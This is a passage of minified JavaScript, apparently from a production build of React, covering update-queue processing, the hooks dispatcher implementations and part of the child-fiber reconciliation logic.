									p = Y.call(nl, p, y);
									break l;
								}
								p = Y;
								break l;
							case 3:
								Y.flags = (Y.flags & -65537) | 128;
							case 0:
								if (
									((Y = H.payload),
									(y =
										typeof Y == "function"
											? Y.call(nl, p, y)
											: Y),
									y == null)
								)
									break l;
								p = R({}, p, y);
								break l;
							case 2:
								Kt = !0;
						}
					}
					(y = i.callback),
						y !== null &&
							((l.flags |= 64),
							g && (l.flags |= 8192),
							(g = u.callbacks),
							g === null ? (u.callbacks = [y]) : g.push(y));
				} else
					(g = {
						lane: y,
						tag: i.tag,
						payload: i.payload,
						callback: i.callback,
						next: null,
					}),
						x === null ? ((v = x = g), (f = p)) : (x = x.next = g),
						(c |= y);
				if (((i = i.next), i === null)) {
					if (((i = u.shared.pending), i === null)) break;
					(g = i),
						(i = g.next),
						(g.next = null),
						(u.lastBaseUpdate = g),
						(u.shared.pending = null);
				}
			} while (!0);
			x === null && (f = p),
				(u.baseState = f),
				(u.firstBaseUpdate = v),
				(u.lastBaseUpdate = x),
				n === null && (u.shared.lanes = 0),
				(ee |= c),
				(l.lanes = c),
				(l.memoizedState = p);
		}
	}
	function bs(l, t) {
		if (typeof l != "function") throw Error(h(191, l));
		l.call(t);
	}
	function Ss(l, t) {
		var e = l.callbacks;
		if (e !== null)
			for (l.callbacks = null, l = 0; l < e.length; l++) bs(e[l], t);
	}
	var la = E(null),
		Ku = E(0);
	function ps(l, t) {
		(l = wt), z(Ku, l), z(la, t), (wt = l | t.baseLanes);
	}
	function Uc() {
		z(Ku, wt), z(la, la.current);
	}
	function Hc() {
		(wt = Ku.current), M(la), M(Ku);
	}
	var Wt = 0,
		L = null,
		al = null,
		yl = null,
		Ju = !1,
		ta = !1,
		Me = !1,
		ku = 0,
		Za = 0,
		ea = null,
		p0 = 0;
	function ml() {
		throw Error(h(321));
	}
	function Cc(l, t) {
		if (t === null) return !1;
		for (var e = 0; e < t.length && e < l.length; e++)
			if (!$l(l[e], t[e])) return !1;
		return !0;
	}
	function qc(l, t, e, a, u, n) {
		return (
			(Wt = n),
			(L = t),
			(t.memoizedState = null),
			(t.updateQueue = null),
			(t.lanes = 0),
			(b.H = l === null || l.memoizedState === null ? ur : nr),
			(Me = !1),
			(n = e(a, u)),
			(Me = !1),
			ta && (n = Es(t, e, a, u)),
			Ts(l),
			n
		);
	}
	function Ts(l) {
		b.H = ln;
		var t = al !== null && al.next !== null;
		if (
			((Wt = 0),
			(yl = al = L = null),
			(Ju = !1),
			(Za = 0),
			(ea = null),
			t)
		)
			throw Error(h(300));
		l === null ||
			El ||
			((l = l.dependencies), l !== null && Xu(l) && (El = !0));
	}
	function Es(l, t, e, a) {
		L = l;
		var u = 0;
		do {
			if ((ta && (ea = null), (Za = 0), (ta = !1), 25 <= u))
				throw Error(h(301));
			if (((u += 1), (yl = al = null), l.updateQueue != null)) {
				var n = l.updateQueue;
				(n.lastEffect = null),
					(n.events = null),
					(n.stores = null),
					n.memoCache != null && (n.memoCache.index = 0);
			}
			(b.H = M0), (n = t(e, a));
		} while (ta);
		return n;
	}
	function T0() {
		var l = b.H,
			t = l.useState()[0];
		return (
			(t = typeof t.then == "function" ? Va(t) : t),
			(l = l.useState()[0]),
			(al !== null ? al.memoizedState : null) !== l && (L.flags |= 1024),
			t
		);
	}
	function Bc() {
		var l = ku !== 0;
		return (ku = 0), l;
	}
	function Yc(l, t, e) {
		(t.updateQueue = l.updateQueue), (t.flags &= -2053), (l.lanes &= ~e);
	}
	function wc(l) {
		if (Ju) {
			for (l = l.memoizedState; l !== null; ) {
				var t = l.queue;
				t !== null && (t.pending = null), (l = l.next);
			}
			Ju = !1;
		}
		(Wt = 0), (yl = al = L = null), (ta = !1), (Za = ku = 0), (ea = null);
	}
	function Gl() {
		var l = {
			memoizedState: null,
			baseState: null,
			baseQueue: null,
			queue: null,
			next: null,
		};
		return (
			yl === null ? (L.memoizedState = yl = l) : (yl = yl.next = l), yl
		);
	}
	function gl() {
		if (al === null) {
			var l = L.alternate;
			l = l !== null ? l.memoizedState : null;
		} else l = al.next;
		var t = yl === null ? L.memoizedState : yl.next;
		if (t !== null) (yl = t), (al = l);
		else {
			if (l === null)
				throw L.alternate === null ? Error(h(467)) : Error(h(310));
			(al = l),
				(l = {
					memoizedState: al.memoizedState,
					baseState: al.baseState,
					baseQueue: al.baseQueue,
					queue: al.queue,
					next: null,
				}),
				yl === null ? (L.memoizedState = yl = l) : (yl = yl.next = l);
		}
		return yl;
	}
	function Gc() {
		return {
			lastEffect: null,
			events: null,
			stores: null,
			memoCache: null,
		};
	}
	function Va(l) {
		var t = Za;
		return (
			(Za += 1),
			ea === null && (ea = []),
			(l = ys(ea, l, t)),
			(t = L),
			(yl === null ? t.memoizedState : yl.next) === null &&
				((t = t.alternate),
				(b.H = t === null || t.memoizedState === null ? ur : nr)),
			l
		);
	}
	function Wu(l) {
		if (l !== null && typeof l == "object") {
			if (typeof l.then == "function") return Va(l);
			if (l.$$typeof === Dl) return Cl(l);
		}
		throw Error(h(438, String(l)));
	}
	function Xc(l) {
		var t = null,
			e = L.updateQueue;
		if ((e !== null && (t = e.memoCache), t == null)) {
			var a = L.alternate;
			a !== null &&
				((a = a.updateQueue),
				a !== null &&
					((a = a.memoCache),
					a != null &&
						(t = {
							data: a.data.map(function (u) {
								return u.slice();
							}),
							index: 0,
						})));
		}
		if (
			(t == null && (t = { data: [], index: 0 }),
			e === null && ((e = Gc()), (L.updateQueue = e)),
			(e.memoCache = t),
			(e = t.data[t.index]),
			e === void 0)
		)
			for (e = t.data[t.index] = Array(l), a = 0; a < l; a++) e[a] = Ue;
		return t.index++, e;
	}
	function Ut(l, t) {
		return typeof t == "function" ? t(l) : t;
	}
	function $u(l) {
		var t = gl();
		return Qc(t, al, l);
	}
	function Qc(l, t, e) {
		var a = l.queue;
		if (a === null) throw Error(h(311));
		a.lastRenderedReducer = e;
		var u = l.baseQueue,
			n = a.pending;
		if (n !== null) {
			if (u !== null) {
				var c = u.next;
				(u.next = n.next), (n.next = c);
			}
			(t.baseQueue = u = n), (a.pending = null);
		}
		if (((n = l.baseState), u === null)) l.memoizedState = n;
		else {
			t = u.next;
			var i = (c = null),
				f = null,
				v = t,
				x = !1;
			do {
				var p = v.lane & -536870913;
				if (p !== v.lane ? (J & p) === p : (Wt & p) === p) {
					var y = v.revertLane;
					if (y === 0)
						f !== null &&
							(f = f.next =
								{
									lane: 0,
									revertLane: 0,
									action: v.action,
									hasEagerState: v.hasEagerState,
									eagerState: v.eagerState,
									next: null,
								}),
							p === Ie && (x = !0);
					else if ((Wt & y) === y) {
						(v = v.next), y === Ie && (x = !0);
						continue;
					} else
						(p = {
							lane: 0,
							revertLane: v.revertLane,
							action: v.action,
							hasEagerState: v.hasEagerState,
							eagerState: v.eagerState,
							next: null,
						}),
							f === null
								? ((i = f = p), (c = n))
								: (f = f.next = p),
							(L.lanes |= y),
							(ee |= y);
					(p = v.action),
						Me && e(n, p),
						(n = v.hasEagerState ? v.eagerState : e(n, p));
				} else
					(y = {
						lane: p,
						revertLane: v.revertLane,
						action: v.action,
						hasEagerState: v.hasEagerState,
						eagerState: v.eagerState,
						next: null,
					}),
						f === null ? ((i = f = y), (c = n)) : (f = f.next = y),
						(L.lanes |= p),
						(ee |= p);
				v = v.next;
			} while (v !== null && v !== t);
			if (
				(f === null ? (c = n) : (f.next = i),
				!$l(n, l.memoizedState) &&
					((El = !0), x && ((e = Pe), e !== null)))
			)
				throw e;
			(l.memoizedState = n),
				(l.baseState = c),
				(l.baseQueue = f),
				(a.lastRenderedState = n);
		}
		return u === null && (a.lanes = 0), [l.memoizedState, a.dispatch];
	}
	function Lc(l) {
		var t = gl(),
			e = t.queue;
		if (e === null) throw Error(h(311));
		e.lastRenderedReducer = l;
		var a = e.dispatch,
			u = e.pending,
			n = t.memoizedState;
		if (u !== null) {
			e.pending = null;
			var c = (u = u.next);
			do (n = l(n, c.action)), (c = c.next);
			while (c !== u);
			$l(n, t.memoizedState) || (El = !0),
				(t.memoizedState = n),
				t.baseQueue === null && (t.baseState = n),
				(e.lastRenderedState = n);
		}
		return [n, a];
	}
	function Ns(l, t, e) {
		var a = L,
			u = gl(),
			n = I;
		if (n) {
			if (e === void 0) throw Error(h(407));
			e = e();
		} else e = t();
		var c = !$l((al || u).memoizedState, e);
		c && ((u.memoizedState = e), (El = !0)), (u = u.queue);
		var i = As.bind(null, a, u, l);
		if (
			(Ka(2048, 8, i, [l]),
			u.getSnapshot !== t ||
				c ||
				(yl !== null && yl.memoizedState.tag & 1))
		) {
			if (
				((a.flags |= 2048),
				aa(9, Fu(), zs.bind(null, a, u, e, t), null),
				fl === null)
			)
				throw Error(h(349));
			n || (Wt & 124) !== 0 || js(a, t, e);
		}
		return e;
	}
	function js(l, t, e) {
		(l.flags |= 16384),
			(l = { getSnapshot: t, value: e }),
			(t = L.updateQueue),
			t === null
				? ((t = Gc()), (L.updateQueue = t), (t.stores = [l]))
				: ((e = t.stores), e === null ? (t.stores = [l]) : e.push(l));
	}
	function zs(l, t, e, a) {
		(t.value = e), (t.getSnapshot = a), Ms(t) && Os(l);
	}
	function As(l, t, e) {
		return e(function () {
			Ms(t) && Os(l);
		});
	}
	function Ms(l) {
		var t = l.getSnapshot;
		l = l.value;
		try {
			var e = t();
			return !$l(l, e);
		} catch {
			return !0;
		}
	}
	function Os(l) {
		var t = ke(l, 2);
		t !== null && et(t, l, 2);
	}
	function Zc(l) {
		var t = Gl();
		if (typeof l == "function") {
			var e = l;
			if (((l = e()), Me)) {
				Qt(!0);
				try {
					e();
				} finally {
					Qt(!1);
				}
			}
		}
		return (
			(t.memoizedState = t.baseState = l),
			(t.queue = {
				pending: null,
				lanes: 0,
				dispatch: null,
				lastRenderedReducer: Ut,
				lastRenderedState: l,
			}),
			t
		);
	}
	function _s(l, t, e, a) {
		return (l.baseState = e), Qc(l, al, typeof a == "function" ? a : Ut);
	}
	function E0(l, t, e, a, u) {
		if (Pu(l)) throw Error(h(485));
		if (((l = t.action), l !== null)) {
			var n = {
				payload: u,
				action: l,
				next: null,
				isTransition: !0,
				status: "pending",
				value: null,
				reason: null,
				listeners: [],
				then: function (c) {
					n.listeners.push(c);
				},
			};
			b.T !== null ? e(!0) : (n.isTransition = !1),
				a(n),
				(e = t.pending),
				e === null
					? ((n.next = t.pending = n), Ds(t, n))
					: ((n.next = e.next), (t.pending = e.next = n));
		}
	}
	function Ds(l, t) {
		var e = t.action,
			a = t.payload,
			u = l.state;
		if (t.isTransition) {
			var n = b.T,
				c = {};
			b.T = c;
			try {
				var i = e(u, a),
					f = b.S;
				f !== null && f(c, i), Rs(l, t, i);
			} catch (v) {
				Vc(l, t, v);
			} finally {
				b.T = n;
			}
		} else
			try {
				(n = e(u, a)), Rs(l, t, n);
			} catch (v) {
				Vc(l, t, v);
			}
	}
	function Rs(l, t, e) {
		e !== null && typeof e == "object" && typeof e.then == "function"
			? e.then(
					function (a) {
						Us(l, t, a);
					},
					function (a) {
						return Vc(l, t, a);
					}
			  )
			: Us(l, t, e);
	}
	function Us(l, t, e) {
		(t.status = "fulfilled"),
			(t.value = e),
			Hs(t),
			(l.state = e),
			(t = l.pending),
			t !== null &&
				((e = t.next),
				e === t
					? (l.pending = null)
					: ((e = e.next), (t.next = e), Ds(l, e)));
	}
	function Vc(l, t, e) {
		var a = l.pending;
		if (((l.pending = null), a !== null)) {
			a = a.next;
			do (t.status = "rejected"), (t.reason = e), Hs(t), (t = t.next);
			while (t !== a);
		}
		l.action = null;
	}
	function Hs(l) {
		l = l.listeners;
		for (var t = 0; t < l.length; t++) (0, l[t])();
	}
	function Cs(l, t) {
		return t;
	}
	function qs(l, t) {
		if (I) {
			var e = fl.formState;
			if (e !== null) {
				l: {
					var a = L;
					if (I) {
						if (dl) {
							t: {
								for (var u = dl, n = bt; u.nodeType !== 8; ) {
									if (!n) {
										u = null;
										break t;
									}
									if (((u = yt(u.nextSibling)), u === null)) {
										u = null;
										break t;
									}
								}
								(n = u.data),
									(u = n === "F!" || n === "F" ? u : null);
							}
							if (u) {
								(dl = yt(u.nextSibling)), (a = u.data === "F!");
								break l;
							}
						}
						Ne(a);
					}
					a = !1;
				}
				a && (t = e[0]);
			}
		}
		return (
			(e = Gl()),
			(e.memoizedState = e.baseState = t),
			(a = {
				pending: null,
				lanes: 0,
				dispatch: null,
				lastRenderedReducer: Cs,
				lastRenderedState: t,
			}),
			(e.queue = a),
			(e = tr.bind(null, L, a)),
			(a.dispatch = e),
			(a = Zc(!1)),
			(n = $c.bind(null, L, !1, a.queue)),
			(a = Gl()),
			(u = { state: t, dispatch: null, action: l, pending: null }),
			(a.queue = u),
			(e = E0.bind(null, L, u, n, e)),
			(u.dispatch = e),
			(a.memoizedState = l),
			[t, e, !1]
		);
	}
	function Bs(l) {
		var t = gl();
		return Ys(t, al, l);
	}
	function Ys(l, t, e) {
		if (
			((t = Qc(l, t, Cs)[0]),
			(l = $u(Ut)[0]),
			typeof t == "object" && t !== null && typeof t.then == "function")
		)
			try {
				var a = Va(t);
			} catch (c) {
				throw c === wa ? Zu : c;
			}
		else a = t;
		t = gl();
		var u = t.queue,
			n = u.dispatch;
		return (
			e !== t.memoizedState &&
				((L.flags |= 2048), aa(9, Fu(), N0.bind(null, u, e), null)),
			[a, n, l]
		);
	}
	function N0(l, t) {
		l.action = t;
	}
	function ws(l) {
		var t = gl(),
			e = al;
		if (e !== null) return Ys(t, e, l);
		gl(), (t = t.memoizedState), (e = gl());
		var a = e.queue.dispatch;
		return (e.memoizedState = l), [t, a, !1];
	}
	function aa(l, t, e, a) {
		return (
			(l = { tag: l, create: e, deps: a, inst: t, next: null }),
			(t = L.updateQueue),
			t === null && ((t = Gc()), (L.updateQueue = t)),
			(e = t.lastEffect),
			e === null
				? (t.lastEffect = l.next = l)
				: ((a = e.next),
				  (e.next = l),
				  (l.next = a),
				  (t.lastEffect = l)),
			l
		);
	}
	function Fu() {
		return { destroy: void 0, resource: void 0 };
	}
	function Gs() {
		return gl().memoizedState;
	}
	function Iu(l, t, e, a) {
		var u = Gl();
		(a = a === void 0 ? null : a),
			(L.flags |= l),
			(u.memoizedState = aa(1 | t, Fu(), e, a));
	}
	function Ka(l, t, e, a) {
		var u = gl();
		a = a === void 0 ? null : a;
		var n = u.memoizedState.inst;
		al !== null && a !== null && Cc(a, al.memoizedState.deps)
			? (u.memoizedState = aa(t, n, e, a))
			: ((L.flags |= l), (u.memoizedState = aa(1 | t, n, e, a)));
	}
	function Xs(l, t) {
		Iu(8390656, 8, l, t);
	}
	function Qs(l, t) {
		Ka(2048, 8, l, t);
	}
	function Ls(l, t) {
		return Ka(4, 2, l, t);
	}
	function Zs(l, t) {
		return Ka(4, 4, l, t);
	}
	function Vs(l, t) {
		if (typeof t == "function") {
			l = l();
			var e = t(l);
			return function () {
				typeof e == "function" ? e() : t(null);
			};
		}
		if (t != null)
			return (
				(l = l()),
				(t.current = l),
				function () {
					t.current = null;
				}
			);
	}
	function Ks(l, t, e) {
		(e = e != null ? e.concat([l]) : null),
			Ka(4, 4, Vs.bind(null, t, l), e);
	}
	function Kc() {}
	function Js(l, t) {
		var e = gl();
		t = t === void 0 ? null : t;
		var a = e.memoizedState;
		return t !== null && Cc(t, a[1])
			? a[0]
			: ((e.memoizedState = [l, t]), l);
	}
	function ks(l, t) {
		var e = gl();
		t = t === void 0 ? null : t;
		var a = e.memoizedState;
		if (t !== null && Cc(t, a[1])) return a[0];
		if (((a = l()), Me)) {
			Qt(!0);
			try {
				l();
			} finally {
				Qt(!1);
			}
		}
		return (e.memoizedState = [a, t]), a;
	}
	function Jc(l, t, e) {
		return e === void 0 || (Wt & 1073741824) !== 0
			? (l.memoizedState = t)
			: ((l.memoizedState = e), (l = Fr()), (L.lanes |= l), (ee |= l), e);
	}
	function Ws(l, t, e, a) {
		return $l(e, t)
			? e
			: la.current !== null
			? ((l = Jc(l, e, a)), $l(l, t) || (El = !0), l)
			: (Wt & 42) === 0
			? ((El = !0), (l.memoizedState = e))
			: ((l = Fr()), (L.lanes |= l), (ee |= l), t);
	}
	function $s(l, t, e, a, u) {
		var n = A.p;
		A.p = n !== 0 && 8 > n ? n : 8;
		var c = b.T,
			i = {};
		(b.T = i), $c(l, !1, t, e);
		try {
			var f = u(),
				v = b.S;
			if (
				(v !== null && v(i, f),
				f !== null &&
					typeof f == "object" &&
					typeof f.then == "function")
			) {
				var x = S0(f, a);
				Ja(l, t, x, tt(l));
			} else Ja(l, t, a, tt(l));
		} catch (p) {
			Ja(
				l,
				t,
				{ then: function () {}, status: "rejected", reason: p },
				tt()
			);
		} finally {
			(A.p = n), (b.T = c);
		}
	}
	function j0() {}
	function kc(l, t, e, a) {
		if (l.tag !== 5) throw Error(h(476));
		var u = Fs(l).queue;
		$s(
			l,
			u,
			t,
			B,
			e === null
				? j0
				: function () {
						return Is(l), e(a);
				  }
		);
	}
	function Fs(l) {
		var t = l.memoizedState;
		if (t !== null) return t;
		t = {
			memoizedState: B,
			baseState: B,
			baseQueue: null,
			queue: {
				pending: null,
				lanes: 0,
				dispatch: null,
				lastRenderedReducer: Ut,
				lastRenderedState: B,
			},
			next: null,
		};
		var e = {};
		return (
			(t.next = {
				memoizedState: e,
				baseState: e,
				baseQueue: null,
				queue: {
					pending: null,
					lanes: 0,
					dispatch: null,
					lastRenderedReducer: Ut,
					lastRenderedState: e,
				},
				next: null,
			}),
			(l.memoizedState = t),
			(l = l.alternate),
			l !== null && (l.memoizedState = t),
			t
		);
	}
	function Is(l) {
		var t = Fs(l).next.queue;
		Ja(l, t, {}, tt());
	}
	function Wc() {
		return Cl(ou);
	}
	function Ps() {
		return gl().memoizedState;
	}
	function lr() {
		return gl().memoizedState;
	}
	function z0(l) {
		for (var t = l.return; t !== null; ) {
			switch (t.tag) {
				case 24:
				case 3:
					var e = tt();
					l = Jt(e);
					var a = kt(t, l, e);
					a !== null && (et(a, t, e), Xa(a, t, e)),
						(t = { cache: jc() }),
						(l.payload = t);
					return;
			}
			t = t.return;
		}
	}
	function A0(l, t, e) {
		var a = tt();
		(e = {
			lane: a,
			revertLane: 0,
			action: e,
			hasEagerState: !1,
			eagerState: null,
			next: null,
		}),
			Pu(l)
				? er(t, e)
				: ((e = vc(l, t, e, a)),
				  e !== null && (et(e, l, a), ar(e, t, a)));
	}
	function tr(l, t, e) {
		var a = tt();
		Ja(l, t, e, a);
	}
	function Ja(l, t, e, a) {
		var u = {
			lane: a,
			revertLane: 0,
			action: e,
			hasEagerState: !1,
			eagerState: null,
			next: null,
		};
		if (Pu(l)) er(t, u);
		else {
			var n = l.alternate;
			if (
				l.lanes === 0 &&
				(n === null || n.lanes === 0) &&
				((n = t.lastRenderedReducer), n !== null)
			)
				try {
					var c = t.lastRenderedState,
						i = n(c, e);
					if (((u.hasEagerState = !0), (u.eagerState = i), $l(i, c)))
						return qu(l, t, u, 0), fl === null && Cu(), !1;
				} catch {
				} finally {
				}
			if (((e = vc(l, t, u, a)), e !== null))
				return et(e, l, a), ar(e, t, a), !0;
		}
		return !1;
	}
	function $c(l, t, e, a) {
		if (
			((a = {
				lane: 2,
				revertLane: Mi(),
				action: a,
				hasEagerState: !1,
				eagerState: null,
				next: null,
			}),
			Pu(l))
		) {
			if (t) throw Error(h(479));
		} else (t = vc(l, e, a, 2)), t !== null && et(t, l, 2);
	}
	function Pu(l) {
		var t = l.alternate;
		return l === L || (t !== null && t === L);
	}
	function er(l, t) {
		ta = Ju = !0;
		var e = l.pending;
		e === null ? (t.next = t) : ((t.next = e.next), (e.next = t)),
			(l.pending = t);
	}
	function ar(l, t, e) {
		if ((e & 4194048) !== 0) {
			var a = t.lanes;
			(a &= l.pendingLanes), (e |= a), (t.lanes = e), of(l, e);
		}
	}
	var ln = {
			readContext: Cl,
			use: Wu,
			useCallback: ml,
			useContext: ml,
			useEffect: ml,
			useImperativeHandle: ml,
			useLayoutEffect: ml,
			useInsertionEffect: ml,
			useMemo: ml,
			useReducer: ml,
			useRef: ml,
			useState: ml,
			useDebugValue: ml,
			useDeferredValue: ml,
			useTransition: ml,
			useSyncExternalStore: ml,
			useId: ml,
			useHostTransitionStatus: ml,
			useFormState: ml,
			useActionState: ml,
			useOptimistic: ml,
			useMemoCache: ml,
			useCacheRefresh: ml,
		},
		ur = {
			readContext: Cl,
			use: Wu,
			useCallback: function (l, t) {
				return (Gl().memoizedState = [l, t === void 0 ? null : t]), l;
			},
			useContext: Cl,
			useEffect: Xs,
			useImperativeHandle: function (l, t, e) {
				(e = e != null ? e.concat([l]) : null),
					Iu(4194308, 4, Vs.bind(null, t, l), e);
			},
			useLayoutEffect: function (l, t) {
				return Iu(4194308, 4, l, t);
			},
			useInsertionEffect: function (l, t) {
				Iu(4, 2, l, t);
			},
			useMemo: function (l, t) {
				var e = Gl();
				t = t === void 0 ? null : t;
				var a = l();
				if (Me) {
					Qt(!0);
					try {
						l();
					} finally {
						Qt(!1);
					}
				}
				return (e.memoizedState = [a, t]), a;
			},
			useReducer: function (l, t, e) {
				var a = Gl();
				if (e !== void 0) {
					var u = e(t);
					if (Me) {
						Qt(!0);
						try {
							e(t);
						} finally {
							Qt(!1);
						}
					}
				} else u = t;
				return (
					(a.memoizedState = a.baseState = u),
					(l = {
						pending: null,
						lanes: 0,
						dispatch: null,
						lastRenderedReducer: l,
						lastRenderedState: u,
					}),
					(a.queue = l),
					(l = l.dispatch = A0.bind(null, L, l)),
					[a.memoizedState, l]
				);
			},
			useRef: function (l) {
				var t = Gl();
				return (l = { current: l }), (t.memoizedState = l);
			},
			useState: function (l) {
				l = Zc(l);
				var t = l.queue,
					e = tr.bind(null, L, t);
				return (t.dispatch = e), [l.memoizedState, e];
			},
			useDebugValue: Kc,
			useDeferredValue: function (l, t) {
				var e = Gl();
				return Jc(e, l, t);
			},
			useTransition: function () {
				var l = Zc(!1);
				return (
					(l = $s.bind(null, L, l.queue, !0, !1)),
					(Gl().memoizedState = l),
					[!1, l]
				);
			},
			useSyncExternalStore: function (l, t, e) {
				var a = L,
					u = Gl();
				if (I) {
					if (e === void 0) throw Error(h(407));
					e = e();
				} else {
					if (((e = t()), fl === null)) throw Error(h(349));
					(J & 124) !== 0 || js(a, t, e);
				}
				u.memoizedState = e;
				var n = { value: e, getSnapshot: t };
				return (
					(u.queue = n),
					Xs(As.bind(null, a, n, l), [l]),
					(a.flags |= 2048),
					aa(9, Fu(), zs.bind(null, a, n, e, t), null),
					e
				);
			},
			useId: function () {
				var l = Gl(),
					t = fl.identifierPrefix;
				if (I) {
					var e = _t,
						a = Ot;
					(e = (a & ~(1 << (32 - Wl(a) - 1))).toString(32) + e),
						(t = "«" + t + "R" + e),
						(e = ku++),
						0 < e && (t += "H" + e.toString(32)),
						(t += "»");
				} else (e = p0++), (t = "«" + t + "r" + e.toString(32) + "»");
				return (l.memoizedState = t);
			},
			useHostTransitionStatus: Wc,
			useFormState: qs,
			useActionState: qs,
			useOptimistic: function (l) {
				var t = Gl();
				t.memoizedState = t.baseState = l;
				var e = {
					pending: null,
					lanes: 0,
					dispatch: null,
					lastRenderedReducer: null,
					lastRenderedState: null,
				};
				return (
					(t.queue = e),
					(t = $c.bind(null, L, !0, e)),
					(e.dispatch = t),
					[l, t]
				);
			},
			useMemoCache: Xc,
			useCacheRefresh: function () {
				return (Gl().memoizedState = z0.bind(null, L));
			},
		},
		nr = {
			readContext: Cl,
			use: Wu,
			useCallback: Js,
			useContext: Cl,
			useEffect: Qs,
			useImperativeHandle: Ks,
			useInsertionEffect: Ls,
			useLayoutEffect: Zs,
			useMemo: ks,
			useReducer: $u,
			useRef: Gs,
			useState: function () {
				return $u(Ut);
			},
			useDebugValue: Kc,
			useDeferredValue: function (l, t) {
				var e = gl();
				return Ws(e, al.memoizedState, l, t);
			},
			useTransition: function () {
				var l = $u(Ut)[0],
					t = gl().memoizedState;
				return [typeof l == "boolean" ? l : Va(l), t];
			},
			useSyncExternalStore: Ns,
			useId: Ps,
			useHostTransitionStatus: Wc,
			useFormState: Bs,
			useActionState: Bs,
			useOptimistic: function (l, t) {
				var e = gl();
				return _s(e, al, l, t);
			},
			useMemoCache: Xc,
			useCacheRefresh: lr,
		},
		M0 = {
			readContext: Cl,
			use: Wu,
			useCallback: Js,
			useContext: Cl,
			useEffect: Qs,
			useImperativeHandle: Ks,
			useInsertionEffect: Ls,
			useLayoutEffect: Zs,
			useMemo: ks,
			useReducer: Lc,
			useRef: Gs,
			useState: function () {
				return Lc(Ut);
			},
			useDebugValue: Kc,
			useDeferredValue: function (l, t) {
				var e = gl();
				return al === null
					? Jc(e, l, t)
					: Ws(e, al.memoizedState, l, t);
			},
			useTransition: function () {
				var l = Lc(Ut)[0],
					t = gl().memoizedState;
				return [typeof l == "boolean" ? l : Va(l), t];
			},
			useSyncExternalStore: Ns,
			useId: Ps,
			useHostTransitionStatus: Wc,
			useFormState: ws,
			useActionState: ws,
			useOptimistic: function (l, t) {
				var e = gl();
				return al !== null
					? _s(e, al, l, t)
					: ((e.baseState = l), [l, e.queue.dispatch]);
			},
			useMemoCache: Xc,
			useCacheRefresh: lr,
		},
		ua = null,
		ka = 0;
	function tn(l) {
		var t = ka;
		return (ka += 1), ua === null && (ua = []), ys(ua, l, t);
	}
	function Wa(l, t) {
		(t = t.props.ref), (l.ref = t !== void 0 ? t : null);
	}
	function en(l, t) {
		throw t.$$typeof === F
			? Error(h(525))
			: ((l = Object.prototype.toString.call(t)),
			  Error(
					h(
						31,
						l === "[object Object]"
							? "object with keys {" +
									Object.keys(t).join(", ") +
									"}"
							: l
					)
			  ));
	}
	function cr(l) {
		var t = l._init;
		return t(l._payload);
	}
	function ir(l) {
		function t(d, o) {
			if (l) {
				var m = d.deletions;
				m === null ? ((d.deletions = [o]), (d.flags |= 16)) : m.push(o);
			}
		}
		function e(d, o) {
			if (!l) return null;
			for (; o !== null; ) t(d, o), (o = o.sibling);
			return null;
		}
		function a(d) {
			for (var o = new Map(); d !== null; )
				d.key !== null ? o.set(d.key, d) : o.set(d.index, d),
					(d = d.sibling);
			return o;
		}
		function u(d, o) {
			return (d = Mt(d, o)), (d.index = 0), (d.sibling = null), d;
		}
		function n(d, o, m) {
			return (
				(d.index = m),
				l
					? ((m = d.alternate),
					  m !== null
							? ((m = m.index),
							  m < o ? ((d.flags |= 67108866), o) : m)
							: ((d.flags |= 67108866), o))
					: ((d.flags |= 1048576), o)
			);
		}
		function c(d) {
			return l && d.alternate === null && (d.flags |= 67108866), d;
		}
		function i(d, o, m, S) {
			return o === null || o.tag !== 6
				? ((o = gc(m, d.mode, S)), (o.return = d), o)
				: ((o = u(o, m)), (o.return = d), o);
		}
		function f(d, o, m, S) {
			var O = m.type;
			return O === Al
				? x(d, o, m.props.children, S, m.key)
				: o !== null &&
				  (o.elementType === O ||
						(typeof O == "object" &&
							O !== null &&
							O.$$typeof === Kl &&
							cr(O) === o.type))
				? ((o = u(o, m.props)), Wa(o, m), (o.return = d), o)
				: ((o = Yu(m.type, m.key, m.props, null, d.mode, S)),
				  Wa(o, m),
				  (o.return = d),
				  o);
		}
		function v(d, o, m, S) {
			return o === null ||
				o.tag !== 4 ||
				o.stateNode.containerInfo !== m.containerInfo ||
				o.stateNode.implementation !== m.implementation
				? ((o = xc(m, d.mode, S)), (o.return = d), o)
				: ((o = u(o, m.children || [])), (o.return = d), o);
		}
		function x(d, o, m, S, O) {
			return o === null || o.tag !== 7
				? ((o = Se(m, d.mode, S, O)), (o.return = d), o)
				: ((o = u(o, m)), (o.return = d), o);
		}
		function p(d, o, m) {
			if (
				(typeof o == "string" && o !== "") ||
				typeof o == "number" ||
				typeof o == "bigint"
			)
				return (o = gc("" + o, d.mode, m)), (o.return = d), o;
			if (typeof o == "object" && o !== null) {
				switch (o.$$typeof) {
					case P:
						return (
							(m = Yu(o.type, o.key, o.props, null, d.mode, m)),
							Wa(m, o),
							(m.return = d),
							m
						);
					case zl:
						return (o = xc(o, d.mode, m)), (o.return = d), o;
					case Kl:
						var S = o._init;
						return (o = S(o._payload)), p(d, o, m);
				}
				if (Ul(o) || Rl(o))
					return (o = Se(o, d.mode, m, null)), (o.return = d), o;
				if (typeof o.then == "function") return p(d, tn(o), m);
				if (o.$$typeof === Dl) return p(d, Qu(d, o), m);
				en(d, o);
			}
			return null;
		}
		function y(d, o, m, S) {
			var O = o !== null ? o.key : null;
			if (
				(typeof m == "string" && m !== "") ||
				typeof m == "number" ||
				typeof m == "bigint"
			)
				return O !== null ? null : i(d, o, "" + m, S);
			if (typeof m == "object" && m !== null) {
				switch (m.$$typeof) {
					case P:
						return m.key === O ? f(d, o, m, S) : null;
					case zl:
						return m.key === O ? v(d, o, m, S) : null;
					case Kl:
						return (
							(O = m._init), (m = O(m._payload)), y(d, o, m, S)
						);
				}
				if (Ul(m) || Rl(m))
					return O !== null ? null : x(d, o, m, S, null);
				if (typeof m.then == "function") return y(d, o, tn(m), S);
				if (m.$$typeof === Dl) return y(d, o, Qu(d, m), S);
				en(d, m);
			}
			return null;
		}
		function g(d, o, m, S, O) {
			if (
				(typeof S == "string" && S !== "") ||
				typeof S == "number" ||
				typeof S == "bigint"
			)
				return (d = d.get(m) || null), i(o, d, "" + S, O);
			if (typeof S == "object" && S !== null) {
				switch (S.$$typeof) {
					case P:
						return (
							(d = d.get(S.key === null ? m : S.key) || null),
							f(o, d, S, O)
						);
					case zl:
						return (
							(d = d.get(S.key === null ? m : S.key) || null),
							v(o, d, S, O)
						);
					case Kl:
						var Z = S._init;
						return (S = Z(S._payload)), g(d, o, m, S, O);
				}
				if (Ul(S) || Rl(S))
					return (d = d.get(m) || null), x(o, d, S, O, null);
				if (typeof S.then == "function") return g(d, o, m, tn(S), O);
